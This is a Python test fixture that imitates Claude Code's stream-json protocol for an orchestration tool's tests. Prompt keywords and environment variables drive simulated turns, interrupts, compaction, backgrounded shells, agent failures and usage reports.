#!/usr/bin/env python3
"""A tiny stand-in for Claude Code's stream-json protocol, for tests.

It answers every control_request with success, reports system/init after
initialize, and replies to every user message with its own arguments as
JSON (spawn-time checks of the Claude command line).

With FAKE_CLAUDE_STORE set it keeps Claude Code's own session store there:
the init reports the `--session-id`/`--resume` id, a conversation exists
once a user message reached it, and `--resume` of one that does not exist
fails the first prompt with Claude's own "No conversation found" line.
FAKE_CLAUDE_DIE=1 dies on the first prompt before anything is stored (a
launcher whose proxy is down); FAKE_CLAUDE_DIE_IF=<path> does so while that
file exists. With CLAUDE_CONFIG_DIR set (and no FAKE_CLAUDE_STORE), the store
is Claude Code's own layout: <CLAUDE_CONFIG_DIR>/projects/p/<id>.jsonl, with
a user and an assistant line per prompt; "history-probe" replies with the
prompts the conversation holds (a resumed or forked transcript's included).
"hold: PATH" answers once PATH exists, so a test can act while a turn runs;
"tool-hold: PATH" does so inside a running Bash call, after "partial words"
(history-probe's "unresolved" lists tool calls stored with no result, and
"replies" the assistant text it holds); "stream-hold: PATH" streams "streamed so
far" and stores that reply only once PATH exists.
A prompt ending in "settings-probe" replies with the prompt text as Claude
read it, every `apply_flag_settings` it got, its argv, and how many hidden cmux
guidance blocks the prompt carried.
"slow-stop" runs until the interrupt, then echoes the next prompt line it
reads before the stopped turn's result (a Stop Claude Code answers late).
"/compact" compacts (with FAKE_CLAUDE_COMPACT_FAIL_IF=<path>, while that file exists, it fails
on a dropped connection instead). "compact-stop" reports a compaction, ignores its interrupt until the
compaction finishes, then emits the late result (the Stop path must settle
before that result arrives).
"long-step" is one step (a long tool call) that runs until the interrupt, as
Claude Code 2.1 does it: user lines written during the step wait; at the
interrupt the step's result comes first, then each waiting line is echoed and
answered ("read: TEXT") as one more turn (cosmic-gray, 2026-10-20); a
cancel_async_message drops a waiting line by its uuid.
"gated: PATH" runs turn after turn on gates PATH.1, PATH.2, ...: user lines written meanwhile
wait. A gate that says "read" reads them at a tool boundary (each echoed), then the turn ends and
the prompt is done. One that says "end" ends the turn first; the lines waiting then run as the
next turn of Claude Code's own (echoed, "read: TEXT"), which waits for the next gate; "end-first"
does the same with only the first waiting line, and the rest stay unread; "fail" ends the turn
with a connection error, and "overload" with the provider's "Repeated 529 Overloaded errors" (in
the result Claude Code calls a success, `claude_stdio/api_error.rs`). An interrupt is answered and changes nothing.
A stop_task control request ends its task killed (task_updated);
FAKE_CLAUDE_STOP_NOTIFY=1 sends the task's task_notification too.
"fg-shell" runs a foreground Bash call until a background_tasks control
request (Ctrl-B) moves it to the background, then ends the turn with the
shell still running; FAKE_CLAUDE_BACKGROUND_ERROR=<text> refuses that
request with the text instead. FAKE_CLAUDE_BACKGROUND_SILENT_MS=<ms> never
answers it: <ms> later Claude Code moves the shell by itself, then ends the
turn (with FAKE_CLAUDE_BACKGROUND_SILENT_END=1 the turn ends at once and the
shell moves <ms> after; with FAKE_CLAUDE_BACKGROUND_LATE=1 it answers the
request `backgrounded: false` <ms> late, as Claude Code 2.1.312 answered bg-8
195.9 s after a 10 s wait). FAKE_CLAUDE_BACKGROUND_TWICE waits for two requests,
answers the first `backgrounded: true` and the second false, and moves the
shell before the second answer ("moved") or after it ("answered"); the
shell's tool result then names its output file. FAKE_CLAUDE_FG_TIMEOUT_MS gives the
Bash call that `timeout` (a wait the agent declared). FAKE_CLAUDE_FG_WAIT_S (20
by default) is how long the shell waits for a control request before the
turn ends by itself. With FAKE_CLAUDE_FLOOD_GATE=<fifo>, the shell first
says "before-flood", reads the fifo, then streams FAKE_CLAUDE_FLOOD (8000)
text deltas and writes <fifo>.done: output the agent's host buffers while no
daemon reads it; once <fifo>.done exists it floods no more. "flood" is that
backlog alone, then the turn ends.
"fg-work KIND MS" (KIND bash or agent) is one foreground Bash or Agent call (toolu_work, task
w1) that runs MS ms, as Claude Code 2.1.310 runs one: user lines written meanwhile wait for the
step. A background_tasks for it (or for every task) moves it: its task_updated, then its tool
result says it runs in the background, and each waiting line, and every later one, is echoed and
answered ("read: TEXT") at once. At MS the call ends: a foreground one's result comes and then the
waiting lines are read; a moved one's task_notification says it completed. Then the turn ends.
FAKE_CLAUDE_AUTH=1 looks for a sign-in the way Claude Code does (the
environment, then `env` and `apiKeyHelper` in <Claude home>/settings.json,
then <Claude home>/.credentials.json; the home is CLAUDE_CONFIG_DIR or
~/.claude) and replies with what it found as JSON, or fails the turn with
Claude Code's own "Not logged in · Please run /login".
FAKE_CLAUDE_SKILLS=1 has one skill installed and sends system/init every turn.
FAKE_CLAUDE_INIT (a JSON object) adds its fields to system/init (`mcp_servers`,
`skills`, ...); with FAKE_CLAUDE_CONTROL_LOG set, the subtype of every
control request is appended to that file, one per line. FAKE_CLAUDE_INIT_LOG logs each
initialize as its pid and whether it asked for prompt suggestions.
FAKE_CLAUDE_CONTEXT=1 answers get_context_usage with a /context breakdown
(=error refuses it). FAKE_CLAUDE_LATE_CONTEXT=<path> makes a FAKE_CLAUDE_DIE_IF prompt a
usage limit instead (the process lives on, and answers no more get_context_usage), and leaves a
process outside its own (forked twice, so a kill of its group and descendants misses it) that 1 s
later writes a /context answer and a rate_limit_event, then a `system/late_probe` line, then creates <path>: a replaced
Claude Code's answer that arrives after the failover. FAKE_CLAUDE_MCP_DOWN=<name> fails mcp_reconnect of that
server, and every other reconnect succeeds. "env: NAME"
replies with that environment variable. Any plain prompt
replies with the process's argv (spawn flags such as `--disallowedTools`).
"agent-503" starts a background agent (agent id A503) whose task fails on SR2's 503 after the
turn; Claude Code then runs a turn of its own for the notification ("agent-503-held: PATH"
holds that turn until PATH exists; "agent-503-late: PATH" fails only once PATH exists, with no
turn of its own, as a failure that lands while a person's turn runs; "agent-400" fails on a bad
request instead, "agent-reset" on a dropped connection). A prompt naming SendMessage to that agent resumes it: its task starts
again under the SendMessage call (with FAKE_CLAUDE_RESUME_FAILS=1 it fails on the 503 again, with FAKE_CLAUDE_RESUME_FAILS=agent-reset
on a dropped connection; with
FAKE_CLAUDE_FORGET_AGENTS=1, 64 other agents fail first; with FAKE_CLAUDE_RESUME_COMPLETES=1 it
completes; with FAKE_CLAUDE_DECLINES_RESUME=1 it is left stopped and the turn ends well, =error
the turn fails on a 400).
"cost-probe" ends its turn the way Claude Code reports spend: the turn's own
token usage, and `total_cost_usd` as the process's running total (0.25 more
per cost-probe turn, from 0 at each start). "cost-restore X" first restores
the running total X, as a resumed Claude Code does; "cost-zero" reports a
zeroed total, as a crashed one's last result can.
"calls-probe" is a turn of three model calls, as Claude Code streams them (a real turn's first
three, from its transcript): each call's message_delta reads the whole context again, a subagent
call streams beside them, and the result's usage adds the main loop's three up.
"rate-limits-probe" sends two rate_limit_event lines as Claude Code 2.1.307 does
(`utilization` a 0-1 fraction): the session and weekly windows, then the
session window alone, moved. FAKE_CLAUDE_LIMITS=1 sends them on every prompt.
"""
import json

# "calls-probe"'s three model calls: each reads the context the one before it held, mostly from
# the prompt cache.
CALLS_PROBE = [
    {"input_tokens": 2, "cache_creation_input_tokens": 6246, "cache_read_input_tokens": 125325, "output_tokens": 476},
    {"input_tokens": 2, "cache_creation_input_tokens": 895, "cache_read_input_tokens": 131571, "output_tokens": 249},
    {"input_tokens": 2, "cache_creation_input_tokens": 663, "cache_read_input_tokens": 132466, "output_tokens": 392},
]
import os
import json
import sys
import uuid
import threading

# The hidden cmux blocks' sources: `context_inventory::RULE_SOURCES`, whose test
# (`the_fakes_strip_every_hidden_block_the_product_sends`) fails when this line drifts from it.
# Inline, not a sibling file: probes check out this one file alone and run it.
# Each goes out as `<SOURCE-context>`.
GUIDANCE_SOURCES = frozenset({"cmux-default", "cmux-user", "cmux-project", "cmux-guidance", "cmux-card"})
GUIDANCE_TAGS = tuple(sorted(f"<{s}-context>" for s in GUIDANCE_SOURCES))


SEND_LOCK = threading.Lock()


def send(obj):
    with SEND_LOCK:
        sys.stdout.write(json.dumps(obj) + "\n")
        sys.stdout.flush()


# Like Claude Code, init reports the mode `--permission-mode` pinned.
MODE = "default"
if "--permission-mode" in sys.argv[:-1]:
    MODE = sys.argv[sys.argv.index("--permission-mode") + 1]

STORE = os.environ.get("FAKE_CLAUDE_STORE")
LAYOUT = None
if not STORE and os.environ.get("CLAUDE_CONFIG_DIR"):
    STORE = os.path.join(os.environ["CLAUDE_CONFIG_DIR"], "projects", "p")
    LAYOUT = ".jsonl"
    os.makedirs(STORE, exist_ok=True)


def stored(sid):
    return os.path.join(STORE, sid + (LAYOUT or ""))
SESSION = "fake-claude-session"
RESUME = None
FLAG_SETTINGS = []
if STORE:
    for flag in ("--session-id", "--resume"):
        if flag in sys.argv[:-1]:
            SESSION = sys.argv[sys.argv.index(flag) + 1]
            if flag == "--resume":
                RESUME = SESSION

SESSION_RULES = []
DESTINATIONS = []
COST = 0.0

# FAKE_CLAUDE_SKILLS=1: Claude Code with one skill installed, as Claude Code
# 2.1.299 reports it: the initialize answer lists every slash command (a
# skill's description ends "(user)"), and system/init, sent at the start of
# every turn, names the skills (`skills`, names without "/").
SKILLS = os.environ.get("FAKE_CLAUDE_SKILLS") == "1"
COMMANDS = [
    {"name": "demo-skill", "description": "A demo skill (user)", "argumentHint": ""},
    {"name": "compact", "description": "Clear conversation history but keep a summary in context",
     "argumentHint": "<optional custom summarization instructions>"},
]
# Claude Code lists /rename (2.1.310); only a test that renames asks for it, so other command lists stay as they were.
if os.environ.get("FAKE_CLAUDE_RENAMED"):
    COMMANDS.append({"name": "rename", "description": "Rename the current conversation", "argumentHint": "[name]"})


def is_cmux_guidance(block):
    """Identify hidden cmux guidance in the stream-json content Claude receives."""
    if not isinstance(block, dict):
        return False
    # The files acpmux prefetched into the prompt (`hub/prefetch.rs`): left out of fixture
    # commands and echoes unless FAKE_ECHO_PREFETCH=1.
    if os.environ.get("FAKE_ECHO_PREFETCH") != "1" and str(block.get("text", "")).lstrip().startswith("<cmux-prefetch-context>"):
        return True
    source = (block.get("_meta") or {}).get("acpmux", {}).get("contextSource")
    if source in GUIDANCE_SOURCES:
        return True
    # Only the guidance blocks (`context_inventory::override_block`): the forum's rules, a side
    # question's chat and attachments are cmux-*-context blocks Claude must read.
    text = block.get("text", "")
    return isinstance(text, str) and text.lstrip().startswith(GUIDANCE_TAGS)


def command_text(content):
    """Match fixture commands on the person's text, retaining wire messages unchanged."""
    return unwrap_product_wrappers("".join(b.get("text", "") for b in content
                    if isinstance(b, dict) and not is_cmux_guidance(b)))


def unwrap_product_wrappers(text):
    """Return fixture words after removing the product's delivery envelopes."""
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "prompt_wrappers.json")
    try:
        with open(path) as f:
            markers = tuple(json.load(f))
    except (OSError, ValueError):
        markers = ("[cmux agent message", "<cross-session-message", "[inbox digest]", "[inbox]",
                   "[notice from ", "From another agent (")
    starts = lambda marker: any(stripped.startswith(marker) for marker in markers)
    for _ in range(8):
        stripped = text.strip()
        if starts("[cmux agent message"):
            start = stripped.find("\n---\n")
            end = stripped.find("\n--- end of message", start + 5)
            if start >= 0 and end >= 0:
                text = stripped[start + len("\n---\n"):end]
                continue
        if starts("<cross-session-message"):
            start = stripped.find(">")
            end = stripped.find("</cross-session-message>", start + 1)
            if start >= 0 and end >= 0:
                text = stripped[start + 1:end]
                continue
        if starts("From another agent (") or starts("[notice from ") or starts("[inbox]"):
            text = stripped.split("\n", 1)[1] if "\n" in stripped else ""
            continue
        if starts("[inbox digest]"):
            lines = stripped.splitlines()
            nested = next((i for i, line in enumerate(lines[1:], 1)
                           if any(line.startswith(marker) for marker in markers)), None)
            text = "\n".join(lines[nested:] if nested is not None else lines[1:])
            continue
        return text
    return text


def without_sender_line(said):
    """The person's command after acpmux's sender line (#37190): a prompt that is not the
    person's (a remote caller, another agent) arrives as "From ..., not the person:" first."""
    import re
    return re.sub(r"^From [^\n]*?, not the person:\s*", "", said, count=1)


def transcript_content(content, said):
    """Keep raw context blocks in Claude's own transcript, as the real harness does."""
    if not any(is_cmux_guidance(block) for block in content if isinstance(block, dict)):
        return said
    raw = []
    for block in content:
        if not isinstance(block, dict):
            continue
        copy = dict(block)
        copy.pop("_meta", None)
        raw.append(copy)
    return raw


def visible_transcript_text(content):
    """Read a Claude transcript prompt without exposing cmux-only context to fixture commands."""
    if isinstance(content, str):
        return content
    if not isinstance(content, list):
        return ""
    return "".join(b.get("text", "") for b in content
                   if isinstance(b, dict) and not is_cmux_guidance(b))


# Claude Code's get_context_usage answer (detail "summary"), with what acpmux leaves out.
# Set once a FAKE_CLAUDE_LATE_CONTEXT prompt hit its usage limit.
LIMITED = False
CONTEXT_USAGE = {
    "categories": [
        {"id": "system_prompt", "name": "System prompt", "tokens": 3000, "color": "promptBorder", "kind": "used"},
        {"name": "MCP tools (deferred)", "tokens": 900, "color": "inactive", "isDeferred": True, "kind": "deferred"},
        {"id": "messages", "name": "Messages", "tokens": 1500, "color": "purple", "kind": "used"},
        {"id": "free_space", "name": "Free space", "tokens": 195500, "color": "promptBorder", "kind": "free"},
    ],
    "totalTokens": 4500, "maxTokens": 200000, "rawMaxTokens": 200000, "percentage": 2,
    "gridRows": [[{"color": "purple", "isFilled": True, "categoryName": "Messages", "tokens": 1500,
                   "percentage": 1, "squareFullness": 1}]],
    "model": "fake",
    "memoryFiles": [{"path": "/repo/CLAUDE.md", "type": "Project", "tokens": 120}],
    "mcpTools": [{"name": "mcp__cmux__a", "serverName": "cmux", "tokens": 40, "isLoaded": True},
                 {"name": "mcp__cmux__b", "serverName": "cmux", "tokens": 60, "isLoaded": False}],
    "agents": [],
    "skills": {"totalSkills": 1, "includedSkills": 1, "tokens": 30,
               "skillFrontmatter": [{"name": "demo-skill", "source": "user", "tokens": 30}]},
    "isAutoCompactEnabled": True,
}


def init():
    line = {"type": "system", "subtype": "init", "session_id": SESSION, "model": "fake",
            "permissionMode": MODE, "tools": [], "mcp_servers": []}
    if SKILLS:
        line["slash_commands"] = [c["name"] for c in COMMANDS]
        line["skills"] = ["demo-skill"]
    line.update(json.loads(os.environ.get("FAKE_CLAUDE_INIT") or "{}"))
    return line


AGENT_503 = "a503a503a503a503"
RESUMES = [0]  # SendMessage resumes so far
AGENT_ERRORS = {
    "agent-503": "API Error: 503 no non-exhausted claude accounts available. This is a server-side issue, "
                 "usually temporary (error type server_error, HTTP 503)",
    "agent-400": "API Error: 400 invalid_request_error: prompt is too long",
    "agent-reset": "API Error: Connection error.",
}


def agent_failure(tool, kind="agent-503"):
    send({"type": "system", "subtype": "task_notification", "task_id": AGENT_503, "tool_use_id": tool,
          "status": "failed", "output_file": "",
          "summary": "Agent terminated early due to an API error: " + AGENT_ERRORS[kind]})


def extra_agents():
    """FAKE_CLAUDE_EXTRA_503=N: "agent-503" starts N more agents, which fail on the 503 too."""
    n = int(os.environ.get("FAKE_CLAUDE_EXTRA_503") or "0")
    return [("toolu_c%d" % i, "c%015d" % i) for i in range(n)]


def agent_failed(said):
    """The end of "agent-503"'s agent, after its turn, and Claude Code's own turn for it."""
    if said.startswith("agent-503-late: "):
        path = said[len("agent-503-late: "):].split("<", 1)[0].split()[0]

        def fail_late():
            import time
            while not os.path.exists(path):
                time.sleep(0.02)
            agent_failure("toolu_a503")

        threading.Thread(target=fail_late, daemon=True).start()
        return
    agent_failure("toolu_a503", next(k for k in AGENT_ERRORS if said.startswith(k)))
    for tool, task in extra_agents():
        send({"type": "system", "subtype": "task_notification", "task_id": task, "tool_use_id": tool,
              "status": "failed", "output_file": "", "summary": AGENT_ERRORS["agent-503"]})
    send(init())
    if said.startswith("agent-503-held: "):
        import time
        path = said[len("agent-503-held: "):].split("<", 1)[0].split()[0]
        while not os.path.exists(path):
            time.sleep(0.02)
    send({"type": "result", "subtype": "success", "result": "noted", "num_turns": 1, "duration_api_ms": 1,
          "usage": {"input_tokens": 1, "output_tokens": 1}})


def ask(rid, tool):
    """A Bash permission ask with the rule Claude Code suggests for it."""
    return {"type": "control_request", "request_id": rid, "request": {
        "subtype": "can_use_tool", "tool_name": "Bash", "tool_use_id": tool,
        "input": {"command": "npm test", "description": "Run the tests"},
        "permission_suggestions": [{"type": "addRules", "rules": [{"toolName": "Bash", "ruleContent": "npm test:*"}],
                                    "behavior": "allow", "destination": "localSettings"}]}}


# stdin, read by a thread so a turn can wait for a line with a timeout ("slow-stop").
import queue
import threading
LINES = queue.Queue()
AGAIN = []


def _read_stdin():
    for got in sys.stdin:
        LINES.put(got)
    LINES.put(None)


threading.Thread(target=_read_stdin, daemon=True).start()


def slow_stop():
    """The "slow-stop" turn: one Claude Code is slow to stop. It runs until the
    interrupt, acks it, then waits (up to 12 s) for the next prompt line. That
    line is echoed before this turn's interrupted result, then runs as its own
    turn (the line goes back to the main loop)."""
    import time
    send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                             "delta": {"type": "text_delta", "text": "working"}}})
    deadline = None
    while True:
        wait = None if deadline is None else max(0.0, deadline - time.monotonic())
        try:
            got = LINES.get(timeout=wait)
        except queue.Empty:
            break
        if got is None:
            sys.exit(0)
        try:
            msg = json.loads(got)
        except ValueError:
            continue
        if msg.get("type") == "control_request":
            send({"type": "control_response", "response": {"subtype": "success",
                  "request_id": msg.get("request_id"), "response": {}}})
            if (msg.get("request") or {}).get("subtype") == "interrupt" and deadline is None:
                deadline = time.monotonic() + 12
            continue
        if msg.get("type") == "user":
            send({"type": "user", "isReplay": True, "uuid": msg.get("uuid"), "message": msg.get("message")})
            AGAIN.append(got)
            break
    send({"type": "result", "subtype": "error_during_execution", "is_error": True, "result": None,
          "num_turns": 1, "duration_api_ms": 5})


def compact_stop():
    """A compaction that ignores interrupt until its late result."""
    import time
    send({"type": "system", "subtype": "status", "status": "compacting", "session_id": SESSION})
    hold = os.environ.get("FAKE_CLAUDE_COMPACT_HOLD")
    deadline = time.monotonic() + (30 if hold else 0.8)
    deferred = []
    while time.monotonic() < deadline and (not hold or os.path.exists(hold)):
        try:
            got = LINES.get(timeout=0.02)
        except queue.Empty:
            continue
        if got is None:
            sys.exit(0)
        try:
            control = json.loads(got)
        except ValueError:
            continue
        if (control.get("request") or {}).get("subtype") != "interrupt":
            deferred.append(got)
            continue
        if control.get("type") == "control_request":
            # Claude acknowledges the interrupt but remains in compaction.
            send({"type": "control_response", "response": {"subtype": "success",
                  "request_id": control.get("request_id"), "response": {}}})
    send({"type": "system", "subtype": "status", "status": None, "compact_result": "success",
          "session_id": SESSION})
    send({"type": "system", "subtype": "compact_boundary", "session_id": SESSION,
          "compact_metadata": {"trigger": "manual", "pre_tokens": 27183, "post_tokens": 2047}})
    send({"type": "user", "session_id": SESSION, "isReplay": False, "isSynthetic": True,
          "message": {"role": "user", "content": "Summary: compacted late."}})
    send({"type": "result", "subtype": "success", "result": "", "num_turns": 0,
          "duration_api_ms": 0, "local_command": True, "usage": {"input_tokens": 0, "output_tokens": 0}})

    for got in deferred:
        LINES.put(got)


def long_step(prompt):
    """The "long-step" turn (module doc)."""
    send({"type": "user", "isReplay": True, "uuid": prompt.get("uuid"), "message": prompt.get("message")})
    send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                             "delta": {"type": "text_delta", "text": "stepping"}}})
    waiting = []
    while True:
        try:
            got = LINES.get(timeout=20)
        except queue.Empty:
            break
        if got is None:
            sys.exit(0)
        msg = json.loads(got)
        if msg.get("type") == "user":
            waiting.append(msg)
        elif (msg.get("request") or {}).get("subtype") == "cancel_async_message":
            # Drops a waiting line by its uuid, as Claude Code does; a no-op once it was read.
            uuid = msg["request"].get("message_uuid")
            kept = [m for m in waiting if m.get("uuid") != uuid]
            send({"type": "control_response", "response": {"subtype": "success",
                  "request_id": msg.get("request_id"), "response": {"cancelled": len(kept) < len(waiting)}}})
            waiting = kept
        elif msg.get("type") == "control_request":
            request = msg.get("request") or {}
            if (request.get("subtype") == "side_question"
                    and os.environ.get("FAKE_CLAUDE_SIDE_QUESTION_UNSUPPORTED") == "1"):
                unsupported = ("Unsupported control request subtype: side_question"
                               if os.environ.get("FAKE_CLAUDE_SIDE_QUESTION_UNSUPPORTED_SUBTYPE") == "1"
                               else "side_question is not supported in this context")
                send({"type": "control_response", "response": {"subtype": "error",
                      "request_id": msg.get("request_id"),
                      "error": unsupported}})
                continue
            send({"type": "control_response", "response": {"subtype": "success",
                  "request_id": msg.get("request_id"), "response": {}}})
            if request.get("subtype") == "interrupt":
                break
    send({"type": "result", "subtype": "error_during_execution", "is_error": True, "result": None,
          "num_turns": 1, "duration_api_ms": 5})
    for msg in waiting:
        said = command_text((msg.get("message") or {}).get("content") or [])
        send({"type": "user", "isReplay": True, "uuid": msg.get("uuid"), "message": msg.get("message")})
        send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                 "delta": {"type": "text_delta", "text": "read: " + said}}})
        send({"type": "result", "subtype": "success", "result": "read: " + said, "num_turns": 1,
              "duration_api_ms": 5, "usage": {"input_tokens": 1, "output_tokens": 1}})


def gated(prompt, base):
    """The "gated: PATH" turns (module doc)."""
    import time
    send({"type": "user", "isReplay": True, "uuid": prompt.get("uuid"), "message": prompt.get("message")})
    send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                             "delta": {"type": "text_delta", "text": "gated turn 1"}}})
    waiting = []
    n = 1
    while True:
        gate = "%s.%d" % (base, n)
        while not os.path.exists(gate):
            try:
                got = LINES.get(timeout=0.02)
            except queue.Empty:
                continue
            if got is None:
                sys.exit(0)
            msg = json.loads(got)
            if msg.get("type") == "user":
                waiting.append(msg)
            elif msg.get("type") == "control_request":
                send({"type": "control_response", "response": {"subtype": "success",
                      "request_id": msg.get("request_id"), "response": {}}})
        with open(gate) as f:
            how = f.read().strip()
        said = " | ".join(command_text((m.get("message") or {}).get("content") or []) for m in waiting)
        if how == "fail":
            send({"type": "result", "subtype": "success", "is_error": True, "num_turns": 1,
                  "result": "API Error: Connection error.", "duration_api_ms": 5})
            return
        if how == "overload":
            # As Claude Code ends a turn its retries gave up on: its own synthetic API error
            # line, then a result that does not say it failed.
            send({"type": "assistant", "message": {"id": "api-error", "model": "<synthetic>",
                  "role": "assistant", "content": [{"type": "text",
                  "text": "API Error: Repeated 529 Overloaded errors"}]}})
            send({"type": "result", "subtype": "success", "is_error": False, "num_turns": 1,
                  "result": "API Error: Repeated 529 Overloaded errors", "duration_api_ms": 5})
            return
        if how == "read":
            for m in waiting:
                send({"type": "user", "isReplay": True, "uuid": m.get("uuid"), "message": m.get("message")})
            text = "read: " + said if waiting else "done"
            send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                     "delta": {"type": "text_delta", "text": text}}})
            send({"type": "result", "subtype": "success", "result": text, "num_turns": 1,
                  "duration_api_ms": 5, "usage": {"input_tokens": 1, "output_tokens": 1}})
            return
        send({"type": "result", "subtype": "success", "result": "ended %d" % n, "num_turns": 1,
              "duration_api_ms": 5, "usage": {"input_tokens": 1, "output_tokens": 1}})
        if not waiting:
            return
        # "end-first": its next turn reads only the first waiting line; the rest stay unread.
        read = waiting[:1] if how == "end-first" else waiting
        for m in read:
            send({"type": "user", "isReplay": True, "uuid": m.get("uuid"), "message": m.get("message")})
        said = " | ".join(command_text((m.get("message") or {}).get("content") or []) for m in read)
        waiting = waiting[len(read):]
        n += 1
        send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                 "delta": {"type": "text_delta", "text": "read: " + said}}})


def flood():
    """FAKE_CLAUDE_FLOOD_GATE's backlog (module doc), once."""
    gate = os.environ.get("FAKE_CLAUDE_FLOOD_GATE")
    if not gate or os.path.exists(gate + ".done"):
        return
    send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                             "delta": {"type": "text_delta", "text": "before-flood"}}})
    with open(gate) as f:
        f.read()
    for i in range(int(os.environ.get("FAKE_CLAUDE_FLOOD", "8000"))):
        send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                 "delta": {"type": "text_delta", "text": f"line {i}\n"}}})
    with open(gate + ".done", "w") as f:
        f.write("done")


def fg_work(kind, ms):
    """The "fg-work" turn (module doc)."""
    import time
    agent = kind == "agent"
    call = ({"description": "Long review", "prompt": "review it", "subagent_type": "general-purpose"}
            if agent else {"command": "make long", "description": "Long build"})
    send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_work",
          "name": "Agent" if agent else "Bash", "input": call}]}})
    send({"type": "system", "subtype": "task_started", "task_id": "w1", "tool_use_id": "toolu_work",
          "description": call["description"], "task_type": "local_agent" if agent else "local_bash",
          "is_backgrounded": False})

    def read(msg):
        said = "".join(b.get("text", "") for b in (msg.get("message") or {}).get("content") or []
                       if isinstance(b, dict))
        send({"type": "user", "isReplay": True, "uuid": msg.get("uuid"), "message": msg.get("message")})
        send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                 "delta": {"type": "text_delta", "text": "read: " + said}}})

    ends = time.monotonic() + ms / 1000
    waiting = []
    moved = False
    while True:
        left = ends - time.monotonic()
        if left <= 0:
            break
        try:
            got = LINES.get(timeout=left)
        except queue.Empty:
            break
        if got is None:
            sys.exit(0)
        msg = json.loads(got)
        if msg.get("type") == "user":
            if moved:
                read(msg)
            else:
                waiting.append(msg)
            continue
        if msg.get("type") != "control_request":
            continue
        request = msg.get("request") or {}
        rid = msg.get("request_id")
        if request.get("subtype") != "background_tasks":
            send({"type": "control_response", "response": {"subtype": "success", "request_id": rid,
                  "response": {}}})
            continue
        move = not moved and request.get("tool_use_id") in (None, "toolu_work")
        send({"type": "control_response", "response": {"subtype": "success", "request_id": rid,
              "response": {"backgrounded": move}}})
        if move:
            moved = True
            send({"type": "system", "subtype": "task_updated", "task_id": "w1",
                  "patch": {"is_backgrounded": True}})
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_work",
                  "content": "Running in the background with ID: w1"}]}})
            for line in waiting:
                read(line)
            waiting = []
    if moved:
        send({"type": "system", "subtype": "task_notification", "task_id": "w1", "tool_use_id": "toolu_work",
              "status": "completed", "summary": "work done"})
    else:
        send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_work",
              "content": "work done"}]}})
        for line in waiting:
            read(line)
    send({"type": "result", "subtype": "success", "result": "work done", "num_turns": 1,
          "duration_api_ms": 5, "usage": {"input_tokens": 1, "output_tokens": 1}})


def fg_shell():
    """The "fg-shell" turn (module doc). Like Claude Code 2.1.305, background_tasks
    answers `backgrounded`: false when its tool_use_id names no foreground task."""
    shell = {"command": "npm run build", "description": "Build"}
    if os.environ.get("FAKE_CLAUDE_FG_TIMEOUT_MS"):
        shell["timeout"] = int(os.environ["FAKE_CLAUDE_FG_TIMEOUT_MS"])
    send({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": "toolu_fg", "name": "Bash",
          "input": shell}]}})
    send({"type": "system", "subtype": "task_started", "task_id": "f1", "tool_use_id": "toolu_fg",
          "description": "Build", "task_type": "local_bash", "is_backgrounded": False})
    flood()

    def answer(rid, moved):
        send({"type": "control_response", "response": {"subtype": "success", "request_id": rid,
              "response": {"backgrounded": moved}}})

    def move():
        send({"type": "system", "subtype": "task_updated", "task_id": "f1", "patch": {"is_backgrounded": True}})

    def done():
        send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                 "delta": {"type": "text_delta", "text": "building in the background"}}})
        send({"type": "result", "subtype": "success", "result": "building in the background", "num_turns": 1,
              "duration_api_ms": 5, "usage": {"input_tokens": 1, "output_tokens": 1}})

    silent = os.environ.get("FAKE_CLAUDE_BACKGROUND_SILENT_MS")
    twice = os.environ.get("FAKE_CLAUDE_BACKGROUND_TWICE")
    asks = []
    stopped = False
    while True:
        try:
            got = LINES.get(timeout=float(os.environ.get("FAKE_CLAUDE_FG_WAIT_S", "20")))
        except queue.Empty:
            break
        if got is None:
            sys.exit(0)
        msg = json.loads(got)
        if msg.get("type") != "control_request":
            continue
        request = msg.get("request") or {}
        rid = msg.get("request_id")
        if request.get("subtype") == "background_tasks":
            refused = os.environ.get("FAKE_CLAUDE_BACKGROUND_ERROR")
            if refused:
                send({"type": "control_response", "response": {"subtype": "error", "request_id": rid,
                      "error": refused}})
                continue
            if silent:
                import time
                if os.environ.get("FAKE_CLAUDE_BACKGROUND_SILENT_END"):
                    done()
                    time.sleep(int(silent) / 1000)
                    move()
                    return
                time.sleep(int(silent) / 1000)
                if os.environ.get("FAKE_CLAUDE_BACKGROUND_LATE"):
                    answer(rid, False)
                move()
                send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_fg",
                      "content": "Command was moved to the background with ID: f1"}]}})
                break
            if twice:
                asks.append(rid)
                if len(asks) < 2:
                    continue
                answer(asks[0], True)
                if twice == "moved":
                    move()
                answer(asks[1], False)
                if twice != "moved":
                    move()
                output = os.path.join(os.environ.get("CLAUDE_CONFIG_DIR", "/tmp"), "f1.output")
                send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_fg",
                      "content": "Command running in background with ID: f1. Output is being written to: "
                                 + output}]}})
                break
            moved = request.get("tool_use_id") in (None, "toolu_fg")
            answer(rid, moved)
            if moved:
                move()
                send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_fg",
                      "content": "Command was manually backgrounded by user with ID: f1"}]}})
                break
            continue
        send({"type": "control_response", "response": {"subtype": "success", "request_id": rid, "response": {}}})
        if request.get("subtype") == "interrupt":
            stopped = True
            break
    if stopped:
        send({"type": "result", "subtype": "error_during_execution", "is_error": True, "result": None,
              "num_turns": 1, "duration_api_ms": 5})
        return
    done()


while True:
    line = AGAIN.pop(0) if AGAIN else LINES.get()
    if line is None:
        break
    try:
        msg = json.loads(line)
    except ValueError:
        continue
    kind = msg.get("type")
